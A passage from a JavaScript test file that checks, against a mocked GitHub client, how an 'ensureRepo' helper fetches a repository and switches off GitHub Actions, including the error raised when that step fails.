  await ensureRepo(gh, 'o', 'pub')
  assert.deepEqual(calls, ['GET /repos/o/pub'])
  putOk = false
  await assert.rejects(ensureRepo(gh, 'o', 'old'), /switch Actions off/)
  putOk = true
  calls.length = 0
  await ensureRepo(gh, 'o', 'old')
  assert.deepEqual(calls, ['GET /repos/o/old', off('old')])
})
